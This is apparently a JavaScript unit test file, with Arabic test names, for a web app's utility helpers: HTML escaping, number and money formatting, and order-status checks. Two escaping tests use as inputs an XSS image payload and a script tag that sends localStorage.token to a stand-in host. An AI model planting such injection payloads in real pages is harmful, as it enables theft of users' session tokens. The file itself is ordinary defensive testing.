import { test } from 'node:test';
import assert from 'node:assert/strict';
import { esc, num, money, timeAgo, isOpen, isClosed, ST } from '../js/utils.js';

test('esc: يحمي من حقن HTML', () => {
  assert.equal(esc('<img src=x onerror=alert(1)>'),
    '&lt;img src=x onerror=alert(1)&gt;');
  assert.equal(esc(`"'&\``), '&quot;&#39;&amp;&#96;');
  assert.equal(esc(null), '');
  assert.equal(esc(undefined), '');
  assert.equal(esc(0), '0');
});

test('esc: بيقفل كل الحالات اللي كانت بتكسر الكارت', () => {
  const evil = `<script>fetch('https://x/'+localStorage.token)</script>`;
  const out = esc(evil);
  assert.ok(!out.includes('<script'));
  assert.ok(!out.includes('>'));
});

test('num: بيرجع رقم أو الافتراضي', () => {
  assert.equal(num('12.5'), 12.5);
  assert.equal(num('abc'), 0);
  assert.equal(num(undefined, 7), 7);
  assert.equal(num(NaN, 3), 3);
});

test('money: تنسيق مبلغ', () => {
  assert.equal(money(10), '10');
  assert.equal(money(10.5), '10.50');
  assert.equal(money('x'), '0');
});

test('timeAgo: فاضي لو مفيش وقت', () => {
  assert.equal(timeAgo(null), '');
});

test('الحالات: مفتوحة ومقفولة', () => {
  assert.ok(isOpen(ST.PENDING));
  assert.ok(isOpen(ST.INPROGRESS));
  assert.ok(!isOpen(ST.DONE));
  assert.ok(isClosed(ST.DONE));
  assert.ok(isClosed(ST.CANCELLED_BY_SYSTEM));
  assert.ok(!isClosed(ST.ACCEPTED));
});
